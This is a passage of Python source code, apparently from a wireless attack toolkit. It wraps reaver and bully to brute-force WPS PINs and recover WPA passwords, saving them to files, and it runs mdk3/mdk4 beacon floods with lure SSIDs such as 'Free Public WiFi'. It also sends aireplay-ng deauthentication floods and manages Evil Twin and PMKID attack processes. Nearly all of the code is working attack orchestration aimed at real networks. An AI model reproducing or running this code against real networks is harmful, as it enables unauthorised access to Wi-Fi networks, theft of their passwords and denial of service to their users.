                self.logger.info(f"Evil Twin services stopped for {attack_id}")
                
            except Exception as e:
                self.logger.error(f"Service stop error: {str(e)}")
                
            finally:
                del self.attack_processes[f"eviltwin_{attack_id}"]
                
    # ==================== WPS ATTACK ====================
    
    def wps_attack(self, adapter: str, bssid: str, channel: int = None,
                  timeout: int = 300, method: str = 'reaver',
                  pixie_dust: bool = True) -> Dict[str, Any]:
        """
        Perform REAL WPS attack
        
        Args:
            adapter: Wireless adapter interface
            bssid: Target BSSID
            channel: Target channel
            timeout: Attack timeout in seconds
            method: Attack method (reaver, bully)
            pixie_dust: Use Pixie Dust attack if available
            
        Returns:
            Attack results dictionary
        """
        if not self.attack_config['wps']['enabled']:
            return {
                'success': False,
                'error': 'WPS attack disabled - reaver or bully not found',
                'install': 'sudo apt install reaver bully'
            }
            
        # Select tool based on method
        if method == 'reaver' and self.tool_paths.get('reaver'):
            tool = 'reaver'
        elif method == 'bully' and self.tool_paths.get('bully'):
            tool = 'bully'
        else:
            # Try the other tool
            if self.tool_paths.get('reaver'):
                tool = 'reaver'
                method = 'reaver'
            elif self.tool_paths.get('bully'):
                tool = 'bully'
                method = 'bully'
            else:
                return {'success': False, 'error': 'No WPS tools available'}
                
        self.logger.info(f"Starting REAL WPS attack on {bssid} using {method}")
        
        attack_id = f"wps_{bssid.replace(':', '')}_{int(time.time())}"
        attack_dir = f"attacks/wps/{attack_id}"
        os.makedirs(attack_dir, exist_ok=True)
        
        self.active_attacks[attack_id] = {
            'type': 'wps',
            'bssid': bssid,
            'channel': channel,
            'method': method,
            'pixie_dust': pixie_dust,
            'start_time': datetime.now(),
            'status': 'running',
            'adapter': adapter,
            'attack_dir': attack_dir
        }
        
        # Start attack in background thread
        def execute_wps_attack():
            try:
                result = None
                
                if method == 'reaver':
                    result = self._reaver_attack_real(adapter, bssid, channel, timeout, pixie_dust, attack_dir)
                elif method == 'bully':
                    result = self._bully_attack_real(adapter, bssid, channel, timeout, attack_dir)
                    
                if result:
                    result['attack_id'] = attack_id
                    result['method'] = method
                    
                    self.attack_results[attack_id] = result
                    
                    if attack_id in self.active_attacks:
                        self.active_attacks[attack_id].update({
                            'end_time': datetime.now(),
                            'status': 'completed',
                            'result': result
                        })
                        
            except Exception as e:
                self.logger.error(f"WPS attack error: {str(e)}")
                if attack_id in self.active_attacks:
                    self.active_attacks[attack_id].update({
                        'end_time': datetime.now(),
                        'status': 'failed',
                        'error': str(e)
                    })
                    
        thread = threading.Thread(target=execute_wps_attack, daemon=True)
        thread.start()
        self.attack_threads[attack_id] = thread
        
        return {
            'success': True,
            'attack_id': attack_id,
            'message': f'WPS attack started using {method}',
            'attack_dir': attack_dir,
            'monitor_url': f'/api/v1/attack/status/{attack_id}'
        }
        
    def _reaver_attack_real(self, adapter: str, bssid: str, channel: int,
                           timeout: int, pixie_dust: bool, attack_dir: str) -> Dict[str, Any]:
        """Perform Reaver attack - REAL"""
        result = {
            'success': False,
            'method': 'reaver',
            'pixie_dust': pixie_dust
        }
        
        log_file = os.path.join(attack_dir, 'reaver.log')
        output_file = os.path.join(attack_dir, 'reaver_output.txt')
        
        try:
            # Set channel
            if channel:
                self._set_adapter_channel(adapter, channel)
            
            # Build reaver command
            cmd = [
                self.tool_paths['reaver'],
                '-i', adapter,
                '-b', bssid,
                '-vv',
                '-K', '1' if pixie_dust else '0',  # Pixie Dust attack
                '-f',  # Don't wait between attempts
                '-N',  # Don't send NACK packets
                '-S'   # Use small DH keys (faster)
            ]
            
            if channel:
                cmd.extend(['-c', str(channel)])
                
            self.logger.info(f"Running reaver: {' '.join(cmd)}")
            
            with open(log_file, 'w') as log_f, open(output_file, 'w') as out_f:
                process = subprocess.Popen(
                    cmd,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,
                    text=True,
                    bufsize=1,
                    universal_newlines=True
                )
                
                # Store process for stopping
                self.attack_processes[f"reaver_{bssid}"] = process
                
                # Monitor output
                start_time = time.time()
                pin_found = False
                password_found = None
                pin = None
                
                for line in iter(process.stdout.readline, ''):
                    log_f.write(line)
                    out_f.write(line)
                    log_f.flush()
                    out_f.flush()
                    
                    # Check for results
                    if 'WPS pin:' in line.lower():
                        # Extract PIN
                        parts = line.split(':')
                        if len(parts) > 1:
                            pin = parts[1].strip()
                            pin_found = True
                            self.logger.info(f"✓ WPS PIN found: {pin}")
                            
                    if 'WPA PSK:' in line:
                        # Extract password
                        parts = line.split(':')
                        if len(parts) > 1:
                            password_found = parts[1].strip().strip("'")
                            result['success'] = True
                            result['password'] = password_found
                            self.logger.info(f"✓ Password found: {password_found}")
                            break
                            
                    if time.time() - start_time > timeout:
                        self.logger.warning(f"Timeout after {timeout} seconds")
                        break
                        
                # Stop process
                process.terminate()
                try:
                    process.wait(timeout=5)
                except subprocess.TimeoutExpired:
                    process.kill()
                    
            if pin_found:
                result['success'] = True
                result['pin'] = pin
                result['message'] = 'WPS PIN found'
                
            if password_found:
                result['message'] = 'Password found via WPS'
                
            # Save PIN to file
            if pin:
                pin_file = os.path.join(attack_dir, 'wps_pin.txt')
                with open(pin_file, 'w') as f:
                    f.write(f"BSSID: {bssid}\n")
                    f.write(f"WPS PIN: {pin}\n")
                    if password_found:
                        f.write(f"Password: {password_found}\n")
                        
            # Save password to file
            if password_found:
                pass_file = os.path.join(attack_dir, 'password.txt')
                with open(pass_file, 'w') as f:
                    f.write(f"BSSID: {bssid}\n")
                    f.write(f"Password: {password_found}\n")
                    
        except Exception as e:
            self.logger.error(f"Reaver attack error: {str(e)}")
            result['error'] = str(e)
            
        return result
        
    def _bully_attack_real(self, adapter: str, bssid: str, channel: int,
                          timeout: int, attack_dir: str) -> Dict[str, Any]:
        """Perform Bully attack - REAL"""
        result = {
            'success': False,
            'method': 'bully'
        }
        
        log_file = os.path.join(attack_dir, 'bully.log')
        
        try:
            # Set channel
            if channel:
                self._set_adapter_channel(adapter, channel)
            
            # Build bully command
            cmd = [
                self.tool_paths['bully'],
                '-b', bssid,
                '-v', '3',
                '-p', 'REAVER_PINS'  # Use reaver PIN database
            ]
            
            if channel:
                cmd.extend(['-c', str(channel)])
                
            cmd.append(adapter)
            
            self.logger.info(f"Running bully: {' '.join(cmd)}")
            
            with open(log_file, 'w') as log_f:
                process = subprocess.Popen(
                    cmd,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,
                    text=True,
                    bufsize=1,
                    universal_newlines=True
                )
                
                # Store process for stopping
                self.attack_processes[f"bully_{bssid}"] = process
                
                # Monitor output
                start_time = time.time()
                pin_found = False
                pin = None
                
                for line in iter(process.stdout.readline, ''):
                    log_f.write(line)
                    log_f.flush()
                    
                    # Check for results
                    if 'pin' in line.lower() and 'found' in line.lower():
                        # Extract PIN
                        parts = line.split()
                        for part in parts:
                            if len(part) == 8 and part.isdigit():
                                pin = part
                                pin_found = True
                                result['success'] = True
                                result['pin'] = pin
                                self.logger.info(f"✓ WPS PIN found: {pin}")
                                break
                                
                    if time.time() - start_time > timeout:
                        self.logger.warning(f"Timeout after {timeout} seconds")
                        break
                        
                # Stop process
                process.terminate()
                try:
                    process.wait(timeout=5)
                except subprocess.TimeoutExpired:
                    process.kill()
                    
            if pin_found and pin:
                result['message'] = 'WPS PIN found'
                
                # Save PIN to file
                pin_file = os.path.join(attack_dir, 'wps_pin.txt')
                with open(pin_file, 'w') as f:
                    f.write(f"BSSID: {bssid}\n")
                    f.write(f"WPS PIN: {pin}\n")
                    
        except Exception as e:
            self.logger.error(f"Bully attack error: {str(e)}")
            result['error'] = str(e)
            
        return result
        
    # ==================== BEACON FLOOD ATTACK ====================
    
    def beacon_flood_attack(self, adapter: str, count: int = 100,
                           ssid_list: List[str] = None, channel: int = 6,
                           interval: int = 100) -> Dict[str, Any]:
        """
        Perform REAL Beacon Flood attack
        
        Args:
            adapter: Wireless adapter interface
            count: Number of fake APs to create
            ssid_list: List of SSIDs to use
            channel: Channel to use
            interval: Beacon interval in milliseconds
            
        Returns:
            Attack results dictionary
        """
        if not self.attack_config['beacon_flood']['enabled']:
            return {
                'success': False,
                'error': 'Beacon flood disabled - mdk3 or mdk4 not found',
                'install': 'sudo apt install mdk4'
            }
            
        # Select tool
        if self.tool_paths.get('mdk4'):
            tool = 'mdk4'
        elif self.tool_paths.get('mdk3'):
            tool = 'mdk3'
        else:
            return {'success': False, 'error': 'No beacon flood tools available'}
            
        self.logger.info(f"Starting REAL Beacon Flood attack with {count} fake APs")
        
        attack_id = f"beaconflood_{int(time.time())}"
        attack_dir = f"attacks/beacon_flood/{attack_id}"
        os.makedirs(attack_dir, exist_ok=True)
        
        # Default SSIDs if not provided
        if not ssid_list:
            ssid_list = [
                "Free Public WiFi",
                "Google Starbucks",
                "ATT WiFi",
                "Xfinity WiFi",
                "Airport Free WiFi",
                "Hotel Guest",
                "Coffee Shop WiFi",
                "Mall Free WiFi",
                "Public Library",
                "City WiFi",
                "FBI Surveillance Van",
                "CIA Secure Network",
                "NSA Monitoring",
                "Police WiFi",
                "FCC Public WiFi",
                "T-Mobile Hotspot",
                "Verizon Free WiFi",
                "Starbucks Guest",
                "McDonalds Free WiFi",
                "Apple Store"
            ]
            
            # Generate more if needed
            while len(ssid_list) < count:
                ssid_list.append(f"FakeAP_{len(ssid_list)}")
                
        # Limit to count
        ssid_list = ssid_list[:count]
        
        self.active_attacks[attack_id] = {
            'type': 'beacon_flood',
            'count': len(ssid_list),
            'channel': channel,
            'tool': tool,
            'start_time': datetime.now(),
            'status': 'running',
            'adapter': adapter,
            'attack_dir': attack_dir
        }
        
        # Start attack in background thread
        def execute_beacon_flood():
            try:
                result = self._beacon_flood_real(adapter, ssid_list, channel, interval, tool, attack_dir)
                result['attack_id'] = attack_id
                result['ssid_count'] = len(ssid_list)
                
                self.attack_results[attack_id] = result
                
                if attack_id in self.active_attacks:
                    self.active_attacks[attack_id].update({
                        'end_time': datetime.now(),
                        'status': 'completed' if result['success'] else 'failed',
                        'result': result
                    })
                    
            except Exception as e:
                self.logger.error(f"Beacon flood error: {str(e)}")
                if attack_id in self.active_attacks:
                    self.active_attacks[attack_id].update({
                        'end_time': datetime.now(),
                        'status': 'failed',
                        'error': str(e)
                    })
                    
        thread = threading.Thread(target=execute_beacon_flood, daemon=True)
        thread.start()
        self.attack_threads[attack_id] = thread
        
        return {
            'success': True,
            'attack_id': attack_id,
            'message': f'Beacon flood started with {len(ssid_list)} fake APs',
            'tool': tool,
            'channel': channel,
            'attack_dir': attack_dir
        }
        
    def _beacon_flood_real(self, adapter: str, ssid_list: List[str], channel: int,
                          interval: int, tool: str, attack_dir: str) -> Dict[str, Any]:
        """Execute beacon flood attack - REAL"""
        result = {
            'success': False,
            'tool': tool
        }
        
        log_file = os.path.join(attack_dir, f'{tool}.log')
        ssid_file = os.path.join(attack_dir, 'ssids.txt')
        
        try:
            # Write SSIDs to file
            with open(ssid_file, 'w') as f:
                for ssid in ssid_list:
                    f.write(f"{ssid}\n")
                    
            # Set channel
            self._set_adapter_channel(adapter, channel)
            
            # Build command based on tool
            if tool == 'mdk4':
                cmd = [
                    self.tool_paths['mdk4'],
                    adapter, 'b',
                    '-n', ssid_file,
                    '-c', str(channel),
                    '-s', str(interval)
                ]
            else:  # mdk3
                cmd = [
                    self.tool_paths['mdk3'],
                    adapter, 'b',
                    '-n', ssid_file,
                    '-c', str(channel),
                    '-s', str(interval)
                ]
                
            self.logger.info(f"Running {tool}: {' '.join(cmd)}")
            
            with open(log_file, 'w') as log_f:
                process = subprocess.Popen(
                    cmd,
                    stdout=log_f,
                    stderr=subprocess.STDOUT,
                    text=True
                )
                
                # Store process for stopping
                self.attack_processes[f"beaconflood_{adapter}"] = process
                
                # Let it run for 30 seconds, then stop
                time.sleep(30)
                
                # Check if still running
                if process.poll() is None:
                    result['success'] = True
                    result['message'] = f'Beacon flood running with {len(ssid_list)} SSIDs'
                    result['running'] = True
                    result['pid'] = process.pid
                else:
                    result['success'] = False
                    result['error'] = f'{tool} process died'
                    
                # Don't stop it - let it run until stopped by user
                    
        except Exception as e:
            self.logger.error(f"Beacon flood execution error: {str(e)}")
            result['error'] = str(e)
            
        return result
        
    # ==================== DEAUTHENTICATION ATTACK ====================
    
    def deauth_attack(self, adapter: str, bssid: str, client_mac: str = None,
                     channel: int = None, count: int = 10, 
                     duration: int = 10, broadcast: bool = False) -> Dict[str, Any]:
        """
        Perform REAL Deauthentication attack
        
        Args:
            adapter: Wireless adapter interface
            bssid: Target BSSID
            client_mac: Specific client MAC
            channel: Target channel
            count: Number of deauth packets (0 = continuous)
            duration: Attack duration in seconds (if count=0)
            broadcast: Send broadcast deauth to all clients
            
        Returns:
            Attack results dictionary
        """
        if not self.attack_config['deauth']['enabled']:
            return {
                'success': False,
                'error': 'Deauth attack disabled - aireplay-ng not found',
                'install': 'sudo apt install aircrack-ng'
            }
            
        self.logger.info(f"Starting REAL Deauth attack on {bssid}")
        
        attack_id = f"deauth_{bssid.replace(':', '')}_{int(time.time())}"
        attack_dir = f"attacks/deauth/{attack_id}"
        os.makedirs(attack_dir, exist_ok=True)
        
        self.active_attacks[attack_id] = {
            'type': 'deauth',
            'bssid': bssid,
            'client_mac': client_mac,
            'channel': channel,
            'count': count,
            'duration': duration,
            'broadcast': broadcast,
            'start_time': datetime.now(),
            'status': 'running',
            'adapter': adapter,
            'attack_dir': attack_dir
        }
        
        # Start attack in background thread
        def execute_deauth():
            try:
                result = self._deauth_attack_real(adapter, bssid, client_mac, channel, count, duration, broadcast, attack_dir)
                result['attack_id'] = attack_id
                
                self.attack_results[attack_id] = result
                
                if attack_id in self.active_attacks:
                    self.active_attacks[attack_id].update({
                        'end_time': datetime.now(),
                        'status': 'completed',
                        'result': result
                    })
                    
            except Exception as e:
                self.logger.error(f"Deauth attack error: {str(e)}")
                if attack_id in self.active_attacks:
                    self.active_attacks[attack_id].update({
                        'end_time': datetime.now(),
                        'status': 'failed',
                        'error': str(e)
                    })
                    
        thread = threading.Thread(target=execute_deauth, daemon=True)
        thread.start()
        self.attack_threads[attack_id] = thread
        
        return {
            'success': True,
            'attack_id': attack_id,
            'message': f'Deauth attack started on {bssid}',
            'attack_dir': attack_dir
        }
        
    def _deauth_attack_real(self, adapter: str, bssid: str, client_mac: str,
                           channel: int, count: int, duration: int,
                           broadcast: bool, attack_dir: str) -> Dict[str, Any]:
        """Execute deauth attack - REAL"""
        result = {
            'success': False
        }
        
        log_file = os.path.join(attack_dir, 'aireplay.log')
        
        try:
            # Set channel if specified
            if channel:
                self._set_adapter_channel(adapter, channel)
            
            # Build aireplay command
            if client_mac and not broadcast:
                cmd = [
                    self.tool_paths['aireplay-ng'],
                    '--deauth', str(count) if count > 0 else '0',
                    '-a', bssid,
                    '-c', client_mac,
                    adapter
                ]
            else:
                cmd = [
                    self.tool_paths['aireplay-ng'],
                    '--deauth', str(count) if count > 0 else '0',
                    '-a', bssid,
                    adapter
                ]
                
            self.logger.info(f"Running aireplay-ng: {' '.join(cmd)}")
            
            with open(log_file, 'w') as log_f:
                if count == 0:
                    # Continuous attack with duration
                    process = subprocess.Popen(
                        cmd,
                        stdout=log_f,
                        stderr=subprocess.STDOUT,
                        text=True
                    )
                    
                    # Store process for stopping
                    self.attack_processes[f"deauth_{bssid}"] = process
                    
                    # Wait for duration
                    time.sleep(duration)
                    
                    # Stop process
                    process.terminate()
                    try:
                        process.wait(timeout=5)
                    except subprocess.TimeoutExpired:
                        process.kill()
                        
                    result['success'] = True
                    result['duration'] = duration
                    result['mode'] = 'continuous'
                    
                else:
                    # Limited packet count
                    process = subprocess.run(
                        cmd,
                        stdout=log_f,
                        stderr=subprocess.STDOUT,
                        text=True,
                        timeout=30
                    )
                    
                    if process.returncode == 0:
                        result['success'] = True
                        result['packets_sent'] = count
                        result['mode'] = 'limited'
                    else:
                        result['error'] = f'aireplay-ng failed with code {process.returncode}'
                        
        except Exception as e:
            self.logger.error(f"Deauth execution error: {str(e)}")
            result['error'] = str(e)
            
        return result
        
    # ==================== HELPER METHODS ====================
    
    def _set_adapter_channel(self, adapter: str, channel: int):
        """Set wireless adapter channel"""
        try:
            # Try iw first (modern)
            cmd = ['sudo', 'iw', 'dev', adapter, 'set', 'channel', str(channel)]
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=5)
            
            if result.returncode != 0:
                # Fallback to iwconfig
                cmd = ['sudo', 'iwconfig', adapter, 'channel', str(channel)]
                subprocess.run(cmd, capture_output=True, text=True, timeout=5)
                
        except Exception as e:
            self.logger.warning(f"Could not set channel {channel} on {adapter}: {e}")
            
    def stop_attack(self, attack_id: str) -> Dict[str, Any]:
        """
        Stop running attack
        
        Args:
            attack_id: Attack ID to stop
            
        Returns:
            Stop result
        """
        if attack_id not in self.active_attacks:
            return {'success': False, 'error': f'Attack {attack_id} not found'}
            
        attack_info = self.active_attacks[attack_id]
        attack_type = attack_info.get('type')
        
        self.logger.info(f"Stopping attack: {attack_id} ({attack_type})")
        
        try:
            # Stop based on attack type
            if attack_type == 'evil_twin':
                self._stop_evil_twin_services_real(attack_id)
                
            elif attack_type == 'beacon_flood':
                adapter = attack_info.get('adapter')
                if f"beaconflood_{adapter}" in self.attack_processes:
                    process = self.attack_processes[f"beaconflood_{adapter}"]
                    process.terminate()
                    try:
                        process.wait(timeout=5)
                    except subprocess.TimeoutExpired:
                        process.kill()
                    del self.attack_processes[f"beaconflood_{adapter}"]
                    
            elif attack_type == 'wps':
                bssid = attack_info.get('bssid')
                for key in ['reaver', 'bully']:
                    process_key = f"{key}_{bssid}"
                    if process_key in self.attack_processes:
                        process = self.attack_processes[process_key]
                        process.terminate()
                        try:
                            process.wait(timeout=5)
                        except subprocess.TimeoutExpired:
                            process.kill()
                        del self.attack_processes[process_key]
                        
            elif attack_type == 'deauth':
                bssid = attack_info.get('bssid')
                if f"deauth_{bssid}" in self.attack_processes:
                    process = self.attack_processes[f"deauth_{bssid}"]
                    process.terminate()
                    try:
                        process.wait(timeout=5)
                    except subprocess.TimeoutExpired:
                        process.kill()
                    del self.attack_processes[f"deauth_{bssid}"]
                    
            elif attack_type == 'pmkid':
                adapter = attack_info.get('adapter')
                if f"pmkid_{adapter}" in self.attack_processes:
                    process = self.attack_processes[f"pmkid_{adapter}"]
                    process.terminate()
                    try:
                        process.wait(timeout=5)
                    except subprocess.TimeoutExpired:
                        process.kill()
                    del self.attack_processes[f"pmkid_{adapter}"]
            
            # Update attack status
            self.active_attacks[attack_id]['status'] = 'stopped'
            self.active_attacks[attack_id]['end_time'] = datetime.now()
            
            # Stop monitoring thread if exists
            if attack_id in self.attack_threads:
                thread = self.attack_threads[attack_id]
                # Threads are daemon, they'll exit when main exits
                del self.attack_threads[attack_id]
            
            return {
                'success': True,
                'attack_id': attack_id,
                'message': f'Attack {attack_id} stopped'
            }
            
        except Exception as e:
            self.logger.error(f"Error stopping attack: {str(e)}")
            return {
                'success': False,
                'error': str(e),
                'attack_id': attack_id
            }
            
    def get_active_attacks(self) -> List[Dict[str, Any]]:
        """Get list of active attacks"""
        active = []
        
        for attack_id, attack_info in self.active_attacks.items():
            if attack_info.get('status') == 'running':
                active.append({
                    'attack_id': attack_id,
                    **attack_info
                })
                
        return active
        
    def get_attack_status(self, attack_id: str) -> Dict[str, Any]:
        """Get detailed attack status"""
        if attack_id not in self.active_attacks:
            return {'success': False, 'error': f'Attack {attack_id} not found'}
            
        status = self.active_attacks[attack_id].copy()
        
        # Add logs if available
        if attack_id in self.attack_logs:
            status['recent_logs'] = self.attack_logs[attack_id][-10:]  # Last 10 logs
            
        # Add result if available
        if attack_id in self.attack_results:
            status['result'] = self.attack_results[attack_id]
            
        return status
        
    def get_attack_results(self, attack_id: str = None) -> Dict[str, Any]:
        """Get attack results"""
        if attack_id:
            return self.attack_results.get(attack_id, {})
        else:
            return self.attack_results
            
    def get_available_attacks(self) -> Dict[str, bool]:
        """Get available attack types based on installed tools"""
        return self.attack_config
        
    def cleanup(self):
        """Cleanup all attacks and resources"""
        self.logger.info("Cleaning up attacks...")
        
        # Stop all active attacks
        for attack_id in list(self.active_attacks.keys()):
            if self.active_attacks[attack_id].get('status') == 'running':
                self.stop_attack(attack_id)
                
        # Cleanup attack processes
        for process_key, process in self.attack_processes.items():
            if isinstance(process, subprocess.Popen) and process.poll() is None:
                process.terminate()
                try:
                    process.wait(timeout=3)
                except:
                    process.kill()
                    
        self.attack_processes.clear()
        self.attack_threads.clear()
        
        self.logger.info("Attack cleanup completed")
        
    def __del__(self):
        """Destructor"""
        self.cleanup()
